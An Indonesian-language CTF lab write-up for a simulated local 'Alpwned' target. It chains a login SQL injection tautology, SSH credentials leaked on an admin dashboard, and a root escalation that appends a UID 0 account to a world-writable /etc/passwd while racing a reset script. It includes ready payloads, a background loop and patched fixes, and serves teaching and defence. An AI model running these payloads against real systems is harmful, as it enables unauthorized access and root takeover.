# Writeup — Lab 06: Alpwned — SQLi → Dashboard Leak → SSH → `/etc/passwd` Race → Root

**Tingkat:** Sedang · **Target lokal:** `http://127.0.0.1:8006` + `ssh ctf@127.0.0.1 -p 8022` (patched: `http://127.0.0.1:8016`, SSH `8026`) · **Target asli:** instance HackerDNA *Alpwned* · **Modul:** Web & API Security + Linux Privilege Escalation

Lab ini adalah **rantai lima tahap dengan dua flag** (user & root), tiruan
lab HackerDNA *Alpwned*. Berbeda dari Lab 04 yang memakai JWT, di sini pintu
masuknya adalah **SQL Injection** di form login. Bug web itu membuka
kredensial SSH, dan kredensial SSH membuka jalan ke miskonfigurasi
`/etc/passwd` yang bisa di-race menuju root.

> **Dua mode pengerjaan:**
> 1. **Lab lokal repo ini** (sudah tersedia): `labs/06-alpwned/`, dijalankan
>    dengan `./setup.sh`. Web vulnerable di port **8006**, web patched di
>    **8016**; SSH vulnerable di port **8022**, SSH patched di **8026**.
>    Login web `guest` / `guest`. Seluruh SSH dan filesystem target
>    disimulasikan di Python + Paramiko — **tidak butuh sudo, tidak membuat
>    akun OS, dan tidak menyentuh `/etc/passwd` komputermu**.
> 2. **Lab asli HackerDNA "Alpwned"**: langkahnya sama, host/flag berbeda
>    (format UUID) dan SSH ada di port 22. Password serta flag target asli
>    tidak ditulis di writeup ini.

---

## Peta serangan

```
[1] Recon HTTP + login form "Tech Corp Employee Portal"
        │  coba guest/guest untuk melihat perilaku normal
        ▼
[2] SQL Injection di form login
        │  username: admin' OR '1'='1   password: x
        │  query f-string -> tautologi OR -> login sebagai admin
        ▼
[3] Dashboard admin membocorkan kredensial SSH
        │  host 127.0.0.1, port 8022, user ctf, password ...
        ▼
[4] SSH sebagai ctf -> baca /home/flag-user.txt       -> FLAG USER
        │
        ▼
[5] Enumerasi: ls -l /etc/passwd, ps aux, cat script reset
        │  /etc/passwd mode 666 + proses root passwd-reset.sh tiap 7 dtk
        ▼
[6] Tambah akun UID 0 ke /etc/passwd + su (race)      -> ROOT
        │  cat /root/flag-root.txt                     -> FLAG ROOT
```

| Flag | Lokasi | Nilai lab lokal (repo ini) | Nilai HackerDNA asli |
| :--- | :--- | :--- | :--- |
| User | `/home/flag-user.txt` | `FLAG{alpwned_sqli_ssh_credential_leak_to_user_7c4e1a92}` | ambil dari instance-mu |
| Root | `/root/flag-root.txt` | `FLAG{alpwned_passwd_race_to_root_3f9b6d10}` | ambil dari instance-mu |

---

## Tahap 1 — Recon & login normal

Target lokal membuka web di **8006** dan SSH simulasi di **8022**:

```bash
# web
curl -i http://127.0.0.1:8006/
# atau buka http://127.0.0.1:8006 di browser

# layanan lain (mirip nmap di target asli)
nmap -sV -p 8006,8022 127.0.0.1
```

Halaman login menampilkan akun demo `guest` / `guest`. Coba login normal
dulu. Setelah masuk, perhatikan:

- Cookie `session` berisi data yang ditandatangani server.
- `/dashboard` untuk guest hanya menampilkan halaman biasa — belum ada
  kredensial.
- Coba akses `/admin` sebagai guest: ditolak `403`.

Tidak ada yang istimewa dari tampilan. Titik menariknya ada di **form login**
dan endpoint `/api/` (indeks kecil layanan).

---

## Tahap 2 — SQL Injection: bypass login admin

Aplikasi versi vulnerable menyusun query login dengan menyisipkan input
langsung ke string SQL (f-string). Kurang lebih:

```python
query = (
    f"SELECT username, password, role FROM users "
    f"WHERE username = '{username}' AND password = '{password}';"
)
row = DB.execute(query).fetchone()
```

Aplikasi memang memblokir beberapa pola (`--`, `/*`, `union`), tetapi itu
**blocklist**, bukan query berparameter. Tautologi `OR` tetap lolos.

Kirim payload:

```bash
curl -i -c cookies.txt -X POST http://127.0.0.1:8006/login \
  --data-urlencode "username=admin' OR '1'='1" \
  --data-urlencode "password=x"
```

Di browser:

- **Username:** `admin' OR '1'='1`
- **Password:** `x` (asal terisi)

Query yang terbentuk:

```sql
SELECT username, password, role FROM users
WHERE username = 'admin' OR '1'='1' AND password = 'x';
```

Karena `AND` diproses lebih dulu, kondisi menjadi:

```sql
username = 'admin' OR ('1'='1' AND password = 'x')
```

Untuk baris `admin`, `username = 'admin'` sudah benar, sehingga pengecekan
password tidak lagi menentukan. Login berhasil sebagai **admin** dan cookie
`session` diberikan.

> Kenapa blocklist tidak cukup? Karakter yang diblokir (`--`, `/*`, `union`)
> tidak dibutuhkan untuk tautologi. Penyerang bisa memvariasikan spasi,
> casing, komentar, atau operator lain. Perbaikan yang benar adalah
> **prepared statement** sehingga input selalu diperlakukan sebagai data.

Periksa cookie/session yang didapat, lalu buka `/dashboard`. Sekarang
tampilannya berubah menjadi **Admin Dashboard**.

---

## Tahap 3 — Dashboard admin membocorkan kredensial SSH

Di dalam Admin Dashboard ada tabel **Internal System Access**:

```
Host      127.0.0.1
SSH Port  8022
Username  ctf
Password  Alpwn3d_Ctf_2026
```

Di lab lokal, kredensial ini memang dipakai oleh server SSH simulasi di port
**8022**. Di instance HackerDNA asli, dashboard serupa menampilkan host,
username, dan password SSH akun `ctf` (password-nya berbeda dan dirotasi).

Ambil HTML mentah bila tampilan terpotong:

```bash
curl -s -b cookies.txt http://127.0.0.1:8006/dashboard | grep -iE 'ssh|password|ctf'
```

**Kredensial bocor di UI admin** adalah temuan penting: bug web (SQLi) saja
tidak memberi root, tetapi kombinasinya dengan kebocoran kredensial memberi
akses ke sistem operasi.

---

## Tahap 4 — SSH sebagai `ctf` & flag user

Login ke SSH simulasi (di lab lokal **wajib** memakai `-p 8022` karena
port 22 asli tidak disentuh):

```bash
ssh ctf@127.0.0.1 -p 8022
# masukkan password dari dashboard: Alpwn3d_Ctf_2026
```

> Jika `ssh` menolak host key karena pernah terhubung sebelumnya, gunakan
> `ssh-keygen -R '[127.0.0.1]:8022'` atau opsi `-o StrictHostKeyChecking=no`
> **hanya di lab lokal**. Host key disimpan di `~/.cyber-ctf/` supaya
> restart `./setup.sh` tidak mengubahnya.

Setelah masuk (prompt `ctf@alpine-prod:~$`), lakukan enumerasi awal:

```bash
id
whoami
hostname
uname -a
cat /etc/os-release
ls -la /home
cat /home/flag-user.txt
```

Hasil penting:

```
uid=1000(ctf) gid=1000(ctf) groups=1000(ctf)
```

Flag user ada di `/home/flag-user.txt` — **bukan** di dalam home `ctf`:

```bash
cat /home/flag-user.txt
# FLAG{alpwned_sqli_ssh_credential_leak_to_user_7c4e1a92}
```

**Flag user didapat.** Jangan berhenti di sini — masih ada flag root.

Coba baca flag root sebagai `ctf`:

```bash
cat /root/flag-root.txt
# cat: /root: Permission denied
```

---

## Tahap 5 — Enumerasi privilege escalation

Lakukan pemeriksaan sistematis:

```bash
id
sudo -l
find / -perm -4000 -type f 2>/dev/null
ls -l /etc/passwd /etc/shadow
ps aux
cat /etc/crontab
cat /usr/local/sbin/passwd-reset.sh
```

Temuan di lab lokal (dan konsep yang sama di HackerDNA asli):

1. **`sudo` tidak bisa dipakai** — user `ctf` tidak punya hak sudo.
2. **SUID `/bin/busybox` ada**, tetapi bukan jalur utama di sini. Di
   container nyata sering dinetralkan `no_new_privs`; di simulasi ini tidak
   ada eksekusi SUID sungguhan.
3. **`/etc/passwd` world-writable:**

   ```bash
   ls -l /etc/passwd
   # -rw-rw-rw- 1 root root ... /etc/passwd
   ```

   Ini miskonfigurasi serius: siapa pun bisa menulis file yang menentukan
   akun dan password sistem.

4. **Ada proses root yang mereset file:**

   ```bash
   ps aux
   # 42 root  /bin/sh /usr/local/sbin/passwd-reset.sh
   # 57 root  sleep 7
   ```

   Isi script (di lab lokal):

   ```sh
   #!/bin/sh
   while true; do
       sleep 7
       cat /etc/passwd.base > /etc/passwd
       chmod 666 /etc/passwd
   done
   ```

   Script ini menimpa isi `/etc/passwd` kembali ke versi awal setiap **7
   detik**, tetapi tidak pernah memperbaiki permission-nya. Itulah yang
   menciptakan **race condition**: entri yang kita tambahkan akan hilang
   saat reset, jadi kita harus menambahkannya dan langsung `su` sebelum
   reset menimpa file.

> Di target HackerDNA asli, nama script, lokasi, dan interval reset bisa
> berbeda. Polanya tetap: cari proses root yang berulang dengan `ps`, lalu
> cek file apa yang ditulis ulang.

---

## Tahap 6 — Tambah akun UID 0 dan menangkan race → root flag

Format `/etc/passwd`:

```
nama:password:UID:GID:GECOS:home:shell
```

Kalau field password berisi `x`, password sebenarnya ada di `/etc/shadow`.
Tetapi kalau field password berisi **hash langsung** (`$5$...` untuk
SHA-256 crypt), `su` bisa memverifikasinya dari `/etc/passwd` saja. Karena
file world-writable, kita bisa menambahkan akun baru dengan **UID 0** dan
password yang kita tentukan sendiri.

### 1. Buat hash password untuk akun baru

Di lab lokal, perintah berikut didukung di shell simulasi:

```bash
openssl passwd -5 'Pwn3d-Alpwned!'
```

Di Alpine/BusyBox asli, gunakan:

```bash
busybox mkpasswd -m sha256 'Pwn3d-Alpwned!'
```

Untuk contoh di writeup ini, hash dengan salt tetap adalah:

```text
$5$c4tKl98TUx2IfX56$Ky9QbyVslv9fffqyDRQlc2lSxPxOgsNmBYGv6u2mOz1
```

Password akun baru adalah `Pwn3d-Alpwned!` — **berbeda** dari password SSH
`Alpwn3d_Ctf_2026`. Jangan tertukar saat `su`.

### 2. Tambahkan entri UID 0 ke `/etc/passwd`

```bash
HASH='$5$c4tKl98TUx2IfX56$Ky9QbyVslv9fffqyDRQlc2lSxPxOgsNmBYGv6u2mOz1'
echo "pwnroot:${HASH}:0:0:root:/root:/bin/sh" >> /etc/passwd
tail -n 2 /etc/passwd
```

Verifikasi cepat:

```bash
grep '^pwnroot:' /etc/passwd
```

### 3. Balapan dengan script reset

Segera setelah menambahkan entri, jalankan:

```bash
su pwnroot
# Password: Pwn3d-Alpwned!
id
# uid=0(pwnroot) gid=0(root) groups=0(root)
cat /root/flag-root.txt
# FLAG{alpwned_passwd_race_to_root_3f9b6d10}
```

**Jika gagal**, kemungkinan script reset menang sebelum `su` selesai membaca
password:

```
su: unknown user pwnroot
# atau
su: Authentication failure
```

Itu bagian dari race. Di lab lokal, **ulangi langkah 2 lalu langsung `su`
lagi**; tidak perlu menebak-nebak. Shell simulasi tidak menjalankan loop
latar belakang (`while true ... &`), jadi cukup ulangi append + `su` dengan
cepat. Jendela reset adalah 7 detik.

Di HackerDNA asli, writeup publik biasanya memakai loop latar belakang yang
menulis ulang entri sambil `su` dicoba berulang, misalnya:

```bash
( while true; do
    grep -q '^pwnroot:' /etc/passwd || \
      echo "pwnroot:${HASH}:0:0:root:/root:/bin/sh" >> /etc/passwd
    sleep 0.2
  done ) &
su pwnroot
```

Prinsipnya sama: **entri harus ada pada saat `su` memverifikasi password**.

### 4. Sebagai root: ambil flag root & temukan semua flag

```bash
id
cat /root/flag-root.txt
find / -type f -name "flag*" 2>/dev/null
```

Hasil di lab lokal:

```
/home/flag-user.txt
/root/flag-root.txt
```

Kedua flag (user & root) sudah didapat. Tutup sesi SSH dengan `exit` sampai
koneksi tertutup.

---

## Rantai kelemahan

| # | Kelemahan | Dampak | Kategori |
| :---: | :--- | :--- | :--- |
| 1 | **SQL Injection** di form login (query dirakit dengan f-string) | Bypass autentikasi → admin | A03 Injection · CWE-89 |
| 2 | **Kredensial SSH ditampilkan di dashboard admin** | Akses awal ke sistem operasi | A01 Broken Access Control · CWE-200 |
| 3 | **`/etc/passwd` world-writable (mode 666)** | Penyerang bisa menambah akun UID 0 | CWE-732 Incorrect Permission Assignment |
| 4 | **Script reset periodik yang bisa di-race** | TOCTOU: entri sempat dipakai sebelum hilang | CWE-367 TOCTOU |
| 5 | **`su` memakai hash password langsung dari `/etc/passwd`** | Akun tambahan dengan hash sendiri langsung diterima | Konfigurasi autentikasi |
| 6 | **Sudo/SUID tidak menjadi jalur utama, tetapi tetap perlu diaudit** | Permukaan eskalasi tambahan | Hardening |
| 7 | **Blocklist karakter sebagai "perlindungan" SQLi** | Tautologi OR tetap lolos | A03 · Pertahanan tidak tepat |

**Inti pembelajarannya:** satu bug web (SQLi) bukan akhir — ia membuka
kredensial, kredensial membuka akses OS, dan miskonfigurasi file permission
di OS mengubah akses itu menjadi root.

---

## Perbaikan (versi patched)

| Lapisan | Perbaikan |
| :--- | :--- |
| Login web | Gunakan **prepared statement/parameterized query** (`WHERE username = ? AND password = ?`), bukan f-string. Jangan andalkan blocklist karakter. |
| Password web | Simpan password sebagai **hash kuat + salt** (mis. `PBKDF2-HMAC-SHA256`, bcrypt, atau Argon2), bukan plaintext. |
| Sesi web | Gunakan **session ID acak opaque di server**; role tidak boleh berasal dari cookie/klaim client. |
| Login web | Rate limit percobaan gagal, pesan error generik, dan logging. |
| Dashboard | **Jangan pernah menampilkan kredensial SSH di UI.** Gunakan secret manager, rotasi otomatis, dan audit akses. |
| SSH | Nonaktifkan password auth dan gunakan **key-based auth**; batasi akses dengan firewall/VPN, nonaktifkan login root. |
| `/etc/passwd` | `chown root:root /etc/passwd && chmod 644 /etc/passwd`. Jangan biarkan user biasa menulis file autentikasi. |
| Reset file | Perbaiki akar masalah permission; jangan memakai script reset yang menciptakan TOCTOU. Gunakan configuration management, `vipw`, `pwck`, dan monitoring integritas file. |
| Root flag | Simpan flag/rahasia dengan permission ketat (`600`, milik root) dan jangan dianggap kontrol akses yang cukup sendirian. |

### Versi patched di repo ini

**Web patched** (`labs/06-alpwned/patched/app.py`, port **8016**):

- Query login memakai parameterized statement `?` di SQLite; payload
  `admin' OR '1'='1` ditolak `401` dengan pesan generik.
- Password disimpan sebagai hash PBKDF2-HMAC-SHA256 + salt; tidak ada
  password plaintext di database.
- Session memakai ID acak opaque yang disimpan server; cookie hanya berisi
  ID sesi, bukan role.
- Panel admin tidak pernah menampilkan kredensial SSH.
- Rate limit login gagal per IP (8 percobaan / 60 detik).

**SSH patched** (`labs/06-alpwned/patched/ssh_server.py`, port **8026**):

- Password authentication dimatikan; hanya `publickey` yang ditawarkan.
- Tidak ada kredensial default atau password statis yang bisa dipakai ulang;
  kredensial `ctf` / `Alpwn3d_Ctf_2026` dari versi vulnerable **ditolak**.
- Tidak ada filesystem simulasi atau `/etc/passwd` world-writable yang bisa
  di-race.

Cara membandingkan:

```bash
# vulnerable
curl -i -c cj.txt -X POST http://127.0.0.1:8006/login \
  --data-urlencode "username=admin' OR '1'='1" --data-urlencode "password=x"
ssh ctf@127.0.0.1 -p 8022        # password dari dashboard -> flag user -> race -> root

# patched
curl -i -X POST http://127.0.0.1:8016/login \
  --data-urlencode "username=admin' OR '1'='1" --data-urlencode "password=x"
# HTTP 401, tidak ada cookie admin
ssh ctf@127.0.0.1 -p 8026        # password auth ditolak
```

---

## Implementasi lokal di repo ini (sudah tersedia)

Lab 06 ditambahkan ke `cyber-ctf` mengikuti pola Lab 01–05. Web memakai
Python 3 stdlib; SSH simulasi memakai **Paramiko** (dipasang otomatis oleh
`./setup.sh` lewat paket `python3-paramiko`). Tidak ada Docker dan tidak ada
sudo yang dibutuhkan untuk Lab 06.

| Komponen | Lokasi |
| :--- | :--- |
| Web vulnerable (port 8006) | `labs/06-alpwned/vulnerable/app.py` |
| SSH vulnerable (port 8022) | `labs/06-alpwned/vulnerable/ssh_server.py` |
| Web patched (port 8016) | `labs/06-alpwned/patched/app.py` |
| SSH patched (port 8026) | `labs/06-alpwned/patched/ssh_server.py` |
| Menjalankan semua server | `./setup.sh` |
| Mematikan semua server | `./cleanup.sh` |
| Verifikasi otomatis | `python3 solution/solve_all.py 6` (19 cek) |

### Kredensial & flag lokal

| Item | Nilai |
| :--- | :--- |
| Login web (vulnerable & patched) | `guest` / `guest` |
| Payload SQLi | username `admin' OR '1'='1`, password `x` |
| SSH vulnerable | `ctf` / `Alpwn3d_Ctf_2026` di `127.0.0.1:8022` |
| Akun root tambahan (dibuat sendiri) | `pwnroot` / `Pwn3d-Alpwned!`, UID 0 |
| Hash SHA-256 crypt contoh | `$5$c4tKl98TUx2IfX56$Ky9QbyVslv9fffqyDRQlc2lSxPxOgsNmBYGv6u2mOz1` |
| Flag user | `FLAG{alpwned_sqli_ssh_credential_leak_to_user_7c4e1a92}` di `/home/flag-user.txt` |
| Flag root | `FLAG{alpwned_passwd_race_to_root_3f9b6d10}` di `/root/flag-root.txt` |
| SSH patched | `127.0.0.1:8026`, key-based saja — password ditolak |

### Yang disimulasikan di SSH vulnerable

- Server SSH nyata di port **8022** (Paramiko), bisa diakses dengan
  `ssh ctf@127.0.0.1 -p 8022` maupun klien Paramiko.
- Filesystem virtual kecil: `/home/flag-user.txt`, `/home/ctf/README.txt`,
  `/root/flag-root.txt`, `/etc/passwd`, `/etc/passwd.base`, `/etc/shadow`,
  `/etc/crontab`, `/usr/local/sbin/passwd-reset.sh`, `/bin/busybox`.
- Perintah shell yang didukung: `id`, `whoami`, `pwd`, `ls [-la]`, `cd`,
  `cat`, `find` (termasuk `-name`, `-type`, `-perm`), `grep`, `head`, `tail`,
  `echo` (dengan redirection `>` / `>>`), `ps`, `sudo`, `su`, `hostname`,
  `uname`, `openssl passwd -5`, `clear`, `exit`, `help`.
- Permission file/direktori dicek seperti Linux: `ctf` tidak bisa membaca
  `/root/flag-root.txt`, tetapi bisa `cat /etc/passwd` dan menulis ke file
  mode `666`.
- Proses latar belakang thread meniru `passwd-reset.sh`: setiap **7 detik**
  menimpa isi `/etc/passwd` dengan versi baseline, tetapi permission tetap
  `666`. Interval bisa diubah lewat env `LAB06_RESET_INTERVAL`.
- `su` mengambil ulang isi `/etc/passwd` **setelah** password diketik,
  sehingga race benar-benar terjadi: kalau reset berjalan di antara append
  dan verifikasi, `su` gagal. Ulangi append + `su` untuk mencoba lagi.
- `openssl passwd -5` di shell simulasi memakai implementasi SHA-256 crypt
  murni Python yang kompatibel dengan `openssl`/`mkpasswd` asli.

### Catatan keamanan

Seluruh bagian "OS" (SSH, filesystem, akun, `/etc/passwd`) **disimulasikan
di dalam proses Python**. Lab ini:

- **tidak** membuat akun Linux,
- **tidak** menyentuh `/etc/passwd` atau `/etc/shadow` milik komputermu,
- **tidak** mengubah password root,
- hanya mengikat port `8006`, `8016`, `8022`, `8026` di `127.0.0.1`
  (bisa diubah lewat env `LAB06_*_BIND` / `LAB06_*_PORT`).

Host key SSH dibuat sekali dan disimpan di `~/.cyber-ctf/` supaya
`known_hosts` tidak berubah setiap restart. `./cleanup.sh` mematikan semua
server; `./cleanup.sh --purge` juga menghapus direktori state tersebut.

### Hint bertahap untuk fasilitator

| Level | Hint |
| :---: | :--- |
| 1 | "Aplikasi login biasanya memakai database. Coba masukkan tanda kutip `'` di username — apakah ada error atau perilaku aneh?" |
| 2 | "Kalau query-nya kira-kira `WHERE username = '<input>' AND password = '<input>'`, bagaimana membuat kondisi username selalu benar tanpa memakai komentar?" |
| 3 | "Login sebagai admin berhasil? Buka `/dashboard` dan baca HTML mentahnya. Ada informasi sistem apa di tabel?" |
| 4 | "Kredensial di dashboard adalah untuk SSH di port 8022. Setelah masuk sebagai `ctf`, cari file flag user di `/home`." |
| 5 | "Jalankan `ls -l /etc/passwd` dan `ps aux`. File apa yang world-writable, dan proses root apa yang berulang?" |
| 6 | "Kalau `/etc/passwd` bisa ditulis, buat akun UID 0 dengan hash password sendiri. Lalu `su` ke akun itu sebelum script reset menghapusnya." |

---

## Pelajaran untuk lomba

1. **SQLi login sering cukup dengan tautologi.** Kalau `--` atau `union`
   diblokir, coba `' OR '1'='1` tanpa komentar. Tapi ingat: blocklist bukan
   perbaikan.
2. **Bug web bisa membuka kredensial OS.** Setelah bypass admin, selalu cari
   data sensitif di halaman/endpoint admin — host, username, password, token,
   atau catatan internal.
3. **Jangan berhenti di flag user.** Cek `id`, `sudo -l`, `ls -l` file
   autentikasi, dan proses yang berjalan sebagai root. Di *Alpwned* ada flag
   kedua di `/root`.
4. **Pahami format `/etc/passwd`.** Hash password bisa ditulis langsung di
   field kedua; `su` akan memverifikasinya. Password akun baru berbeda dari
   password SSH yang dipakai untuk masuk.
5. **Race condition itu soal timing.** Kalau ada proses reset periodik,
   tulis ulang entri dan langsung autentikasi sebelum reset menang. Baca
   pesan gagal (`unknown user` vs `Authentication failure`) untuk tahu apa
   yang terjadi.
6. **Bedakan `su` dan `sudo`.** `su` meminta password akun tujuan; `sudo`
   meminta password sendiri dan butuh hak sudoers. Di lab ini `sudo` bukan
   jalurnya.
7. **Perbaikan harus di akar masalah.** Query berparameter (bukan blocklist),
   hash password kuat, session server-side, jangan tampilkan kredensial di
   UI, SSH key-based, dan permission `/etc/passwd` yang benar (`644`,
   `root:root`) tanpa script reset yang menciptakan TOCTOU.
8. **Tetap etis.** Semua teknik ini hanya untuk lab/target dengan izin
   tertulis. Jangan pernah dijalankan pada sistem milik orang lain.

---

## Referensi

- HackerDNA — *Alpwned*: https://hackerdna.com/labs/alpwned
- Writeup target eksternal di repo ini: [`alpwned-hackerdna.md`](alpwned-hackerdna.md)
- OWASP Top 10: A01 Broken Access Control, A03 Injection, A07 Identification
  and Authentication Failures
- CWE-89 SQL Injection · CWE-732 Incorrect Permission Assignment ·
  CWE-367 TOCTOU · CWE-200 Exposure of Sensitive Information
- PortSwigger — SQL Injection:
  https://portswigger.net/web-security/sql-injection
- Linux `passwd(5)` — format file `/etc/passwd`
- MITRE ATT&CK: T1190 Exploit Public-Facing Application, T1078 Valid Accounts,
  T1068 Exploitation for Privilege Escalation
- Writeup publik Alpwned (SQLi → SSH → `/etc/passwd` race):
  https://ctf.spawn2pwn.cv/posts/alpwned/
